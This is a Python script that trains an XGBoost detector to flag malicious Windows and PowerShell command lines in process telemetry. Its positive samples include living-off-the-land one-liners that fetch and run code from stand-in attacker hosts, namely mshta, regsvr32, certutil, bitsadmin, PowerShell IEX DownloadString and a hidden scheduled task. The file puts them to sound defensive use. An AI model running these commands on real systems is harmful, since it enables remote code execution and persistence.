"""Train the command-line model on PowerShell payloads plus Windows process telemetry.

The feature contract lives in CommandLineEngine so training and inference cannot drift.
"""
from __future__ import annotations

import base64
from pathlib import Path
import random
import sys
import tarfile

import pandas as pd
import xgboost as xgb
from sklearn.metrics import classification_report, roc_auc_score
from sklearn.model_selection import train_test_split

PROJECT_ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(PROJECT_ROOT / "backend"))
sys.path.insert(0, str(PROJECT_ROOT / "scripts"))

from app.engines.cmdline_engine import CommandLineEngine  # noqa: E402
from model_manifest import (  # noqa: E402
    classification_metrics,
    label_counts,
    split_record,
    write_manifest,
)

ARCHIVE_PATH = PROJECT_ROOT / "ast_ps1_by_label.tar.gz"
MODEL_PATH = PROJECT_ROOT / "backend" / "app" / "models" / "xgboost_cmdline_model.json"
FEATURE_NAMES = CommandLineEngine.FEATURE_NAMES

USER_DIRS = [
    r"C:\Users\analyst\Desktop", r"C:\Users\analyst\Downloads",
    r"C:\Users\analyst\AppData\Local\Temp", r"C:\Users\Public",
    r"C:\Users\analyst\AppData\Roaming",
]
APP_DIRS = [
    r"C:\Program Files\Google\Chrome\Application",
    r"C:\Program Files (x86)\Google\Chrome\Application",
    r"C:\Program Files\Microsoft Office\root\Office16",
    r"C:\Program Files (x86)\KeePass Password Safe 2",
    r"C:\Program Files\Microsoft VS Code",
    r"C:\Program Files\Windows Media Player",
    r"C:\Program Files (x86)\Internet Explorer",
    r"C:\Windows\System32", r"C:\Windows\SysWOW64", r"D:\Tools\bin",
]
SYSTEM_BINARIES = [
    "svchost.exe", "services.exe", "taskhost.exe", "wininit.exe", "lsass.exe",
    "SearchIndexer.exe", "DllHost.exe", "notepad.exe", "conhost.exe", "wuauclt.exe",
    "csrss.exe", "spoolsv.exe", "explorer.exe", "RuntimeBroker.exe", "sppsvc.exe",
    "wmpnetwk.exe", "dwm.exe", "lsm.exe", "winlogon.exe", "smss.exe",
]
APP_BINARIES = [
    "chrome.exe", "msedge.exe", "KeePass.exe", "WINWORD.EXE", "EXCEL.EXE",
    "Code.exe", "SearchProtocolHost.exe", "wmpnetwk.exe", "iexplore.exe", "DumpIt.exe",
]
# Shapes seen in real memory captures. Listing them explicitly stops the model from
# treating "long argument list" or "single quoted path" as malicious on its own.
REAL_SHAPES = [
    '--type=watcher --main-thread-id=2312 --on-initialized-event-handle=12 --parent-handle=164 /prefetch:6',
    '--type=gpu-process --field-trial-handle=920,18321715965689748971,11882971420757355211,131072 '
    '--use-gl=swiftshader-webgl /prefetch:2',
    '--type=renderer --lang=en-US --num-raster-threads=1 --disable-gpu-compositing '
    '--renderer-client-id=11 --no-v8-untrusted-code-mitigations',
    '--type=utility --service-sandbox-type=network --service-request-channel-token=7874901870054399126 /prefetch:8',
    '--type=crashpad-handler "--database=C:\\Users\\analyst\\AppData\\Local\\Temp\\crate" /prefetch:7',
    '/Embedding', '/V', '-k netsvcs', '-k DcomLaunch', '-k RPCSS', '%1', '-Embedding',
    '/Processid:{76D0CB12-7604-4048-B83C-1005C7DDC503}',
    'ShellExperienceHost', '--no-sandbox', '--disable-features=Translate --enable-features=NetworkService',
]
DOCUMENTS = [
    "notes.txt", "report.docx", "inventory.csv", "Hidden.kdbx", "Hidden.docx",
    "budget.xlsx", "trace.log", "secrets.txt", "settings.ini", "main.py",
]
LOLBIN_PAYLOADS = [
    'mshta.exe http://185.220.101.4/a.hta',
    'mshta.exe javascript:a=GetObject("script:http://evil/x.sct").Exec();close();',
    'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ";document.write();'
    'new ActiveXObject("WScript.Shell").Run("calc")',
    'regsvr32.exe /s /u /i:http://evil/x.sct scrobj.dll',
    'bitsadmin.exe /transfer job /download /priority normal http://evil/a.exe C:\\Users\\Public\\a.exe',
    'certutil.exe -urlcache -split -f http://evil/a.exe C:\\Users\\Public\\a.exe',
    'certutil -decode C:\\Users\\Public\\a.b64 C:\\Users\\Public\\a.exe',
    'powershell.exe -ExecutionPolicy Bypass -File "C:\\Users\\analyst\\AppData\\Local\\Temp\\dropper.ps1"',
    'powershell.exe -WindowStyle Hidden -File "C:\\Users\\Public\\stage.ps1"',
    'powershell -exec bypass -c "iex (new-object net.webclient).downloadstring(\'http://185.220.101.4/a\')"',
    'powershell.exe -c "IEX(New-Object Net.WebClient).DownloadString(\'http://evil.example/x.ps1\')"',
    'wscript.exe "C:\\Users\\analyst\\AppData\\Roaming\\invoice.vbs"',
    'C:\\Users\\analyst\\AppData\\Roaming\\svchost.exe',
    'schtasks.exe /create /tn Updater /tr "powershell -w hidden -c iex(iwr http://evil/a)" /sc minute /mo 5',
]


def system_negatives(count: int, rng: random.Random):
    flags = ["", " /V", " /Embedding", " -k netsvcs", " -k DcomLaunch", " /Processid:{guid}",
             " /factory", " -p -s CryptSvc", " /c dir", " ShellExperienceHost"]
    for _ in range(count):
        binary = rng.choice(SYSTEM_BINARIES)
        flag = rng.choice(flags).replace("guid", "00000000-0000-0000-0000-000000000000")
        for template in (
            fr'"C:\Windows\System32\{binary}"{flag}', f"{binary}{flag}",
            fr"%SystemRoot%\system32\{binary}{flag}", fr'"C:\Windows\syswow64\{binary}"{flag}',
        ):
            yield template, 0


def app_negatives(count: int, rng: random.Random):
    for _ in range(count):
        directory, exe = rng.choice(APP_DIRS), rng.choice(APP_BINARIES)
        shape = rng.randrange(5)
        if shape == 0:  # quoted path only, no arguments at all
            yield f'"{directory}\\{exe}"', 0
        elif shape == 1:  # unquoted path, no arguments
            yield f"{directory}\\{exe}", 0
        elif shape == 2:  # path plus one rarely-seen but benign switch
            yield f'"{directory}\\{exe}" {rng.choice(REAL_SHAPES)}', 0
        elif shape == 3:  # browser-style long argument list
            parts = [f'"{directory}\\{exe}"'] + [rng.choice(REAL_SHAPES) for _ in range(rng.randrange(1, 8))]
            yield " ".join(parts), 0
        else:  # a user opening a document or password database
            yield f'"{directory}\\{exe}" "{rng.choice(USER_DIRS)}\\{rng.choice(DOCUMENTS)}"', 0
        if rng.random() < 0.2:  # benign script launches from a profile are routine
            launcher = rng.choice(["python.exe", "wscript.exe", "cmd.exe"])
            yield (f'"C:\\Windows\\System32\\{launcher}" "{rng.choice(USER_DIRS)}\\'
                   f'{rng.choice(["update.py", "build.bat", "setup.vbs"])}"'), 0


def encoded_positives(count: int, rng: random.Random):
    templates = [
        "powershell.exe -NoP -W Hidden -Enc {payload}",
        "powershell.exe -nop -w hidden -encodedcommand {payload}",
        "cmd.exe /c powershell -w hidden -enc {payload}",
        'wmic.exe process call create "powershell -enc {payload}"',
        'mshta vbscript:CreateObject("Wscript.Shell").Run("powershell -w hidden -enc {payload}")(window.close)',
    ]
    for _ in range(count):
        blob = bytes(rng.randrange(256) for _ in range(rng.randrange(40, 400)))
        yield rng.choice(templates).replace("{payload}", base64.b64encode(blob).decode()), 1
        yield rng.choice(LOLBIN_PAYLOADS), 1


def archive_positives(archive_path: Path, rng: random.Random):
    """Render labelled malicious scripts as the command line that would launch them.

    Script text is not a command line; what the dump contains is the launcher, its
    flags, and - for the encoded variants - the real payload bytes.
    """
    with tarfile.open(archive_path, "r:gz") as archive:
        for member in archive:
            if not member.isfile() or not member.name.lower().endswith(".ps1"):
                continue
            if "1" not in Path(member.name).parts:
                continue
            source = archive.extractfile(member)
            if source is None:
                continue
            text = source.read(1200).decode("utf-8", errors="ignore").strip()
            if len(text) < 20:
                continue
            if rng.random() < 0.5:
                blob = base64.b64encode(text.encode("utf-8", "ignore")).decode()
                yield f"powershell.exe -NoP -W Hidden -EncodedCommand {blob}", 1
            else:
                name = Path(member.name).stem
                yield (f'powershell.exe -ExecutionPolicy Bypass -File '
                       f'"{rng.choice(USER_DIRS)}\\{name}.ps1"'), 1


def main() -> None:
    if not ARCHIVE_PATH.exists():
        raise FileNotFoundError(f"Training archive not found: {ARCHIVE_PATH}")
    rng = random.Random(42)
    rows: list[list[float]] = []
    labels: list[int] = []
    for generator in (
        system_negatives(2000, rng), app_negatives(6000, rng),
        encoded_positives(15000, rng), archive_positives(ARCHIVE_PATH, rng),
    ):
        for command, label in generator:
            rows.append(CommandLineEngine.extract_features(command).iloc[0].tolist())
            labels.append(label)
    X = pd.DataFrame(rows, columns=FEATURE_NAMES)
    y = pd.Series(labels, name="label")
    X_train, X_test, y_train, y_test = train_test_split(
        X, y, test_size=0.2, random_state=42, stratify=y
    )
    params = dict(
        n_estimators=400, max_depth=6, learning_rate=0.05, subsample=0.8,
        colsample_bytree=0.9, random_state=42, eval_metric="logloss",
        tree_method="hist",
    )
    model = xgb.XGBClassifier(**params)
    model.fit(X_train, y_train)
    predictions = model.predict_proba(X_test)[:, 1]
    metrics = classification_metrics(y_test, model.predict(X_test), predictions)
    split = split_record(
        "random_stratified",
        train_rows=len(X_train),
        test_rows=len(X_test),
        test_size=0.2,
        random_state=42,
        stratified=True,
        fit_scope="train_split_only",
        case_aware=False,
        notes=(
            "Rows are synthetic system/app negatives, encoded positives and "
            "labelled PowerShell archive scripts; there is no case grouping."
        ),
    )
    print(classification_report(y_test, model.predict(X_test), digits=4))
    print(f"Held-out ROC AUC: {roc_auc_score(y_test, predictions):.4f}")
    MODEL_PATH.parent.mkdir(parents=True, exist_ok=True)
    model.save_model(MODEL_PATH)

    manifest = write_manifest(
        MODEL_PATH,
        engine="cmdline",
        dataset_name="cmdline_training_data",
        dataset_path=ARCHIVE_PATH,
        dataset_rows=len(X),
        dataset_label_counts=label_counts(y),
        feature_names=FEATURE_NAMES,
        feature_schema_version="cmdline-10features-v1",
        features_mode="command-line",
        split=split,
        params=params,
        metrics=metrics,
        seed=42,
        notes=(
            "Dataset hash covers the PowerShell archive only; synthetic rows "
            "are generated deterministically from seed 42."
        ),
    )
    print(f"Saved {MODEL_PATH} ({len(X):,} records, {len(FEATURE_NAMES)} features)")
    print(f"Saved provenance manifest: {manifest.name}")


if __name__ == "__main__":
    main()
